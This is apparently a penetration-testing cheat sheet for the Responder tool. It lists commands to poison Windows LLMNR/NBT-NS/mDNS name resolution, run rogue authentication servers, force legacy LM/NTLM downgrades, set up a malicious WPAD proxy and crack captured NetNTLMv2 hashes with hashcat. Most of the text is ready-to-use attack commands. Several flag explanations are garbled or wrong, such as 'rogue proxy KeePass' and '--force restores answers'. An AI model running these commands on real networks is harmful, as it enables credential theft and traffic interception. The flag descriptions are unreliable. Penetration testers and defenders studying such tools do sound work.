# Introduction
+ Responder is a LLMNR / NBT-NS / mDNS poisoner that answers Windows name-resolution queries positionally in its favor.
+ Runs rogue auth servers (HTTP, SMB, FTP, LDAP, POP3…) so users hitting mistyped paths hand you NetNTLMv2 hashes to crack.
+ Classic first move on an on-site Windows engagement — pair with hashcat -m 5600 to recover plaintext from captured hashes.

# Commands
1. **Poison on an interface and listen (default mode):**
```bash
$ sudo responder -I eth0 -rdwv
```
+ `-r` answers wpad proxy, `-d` answers DHCPv6/DNS, `-w` starts the WPAD rogue-server module (on by default in recent versions), `-v` verbose.

2. **Analyze passively — poison nothing, just observe the traffic:**
```bash
$ sudo responder -I eth0 -A
```
+ safe mode for finding hosts and existing name-abuse patterns before going loud.

3. **Force older LM / NTLM responses for legacy targets:**
```bash
$ sudo responder -I eth0 --lm --force
```
+ `--force` restores answers even when the target dropped them.

4. **Poison with the malicious WPAD proxy answer:**
```bash
$ sudo responder -I eth0 -P -v
```
+ `-P` makes the poisoner respond with an on-path HTTP proxy — takes redirection beyond mere hash capture.

5. **Final product — crack a captured hash:**
```bash
$ hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt
```
+ hashes are stored in `/usr/local/responder/logs/` (or the `responder/logs` dir in CSV-like files).

## Options
+ *-I*      : network interface to bind (watch out for VPN interfaces).
+ *-A*      : analyze mode — listen only, no poisoning.
+ *-r*      : answer for the `wpad` host name (rogue proxy KeePass).
+ *-d*      : answer DHCPv6 / DNS for `wpad` too.
+ *--lm*    : force legacy LM / NTLMv1 downwards.
+ *--lm-off* : disable LM answers (default in most builds).
+ *-P*      : enable the WPAD http-proxy module.
+ *-wd* / *-v* : write log files / verbose output.

## Notes
+ On Kali: `apt install responder` (newer Kali also has `multi_TLS` challenges enabled by default).
+ On Arch: install via AUR (`yay -S responder`) — it is not in the base repos.
+ Must run as root; bind on all interfaces with `-I ALL`.
+ Disable your own mDNS/LLMNR (and turn off your local name resolution) to avoid bickering with yourself.
+ Modern hardened boxes have LLMNR/NBT-NS disabled — then mitm6 or dns spoofing may be the fallback.
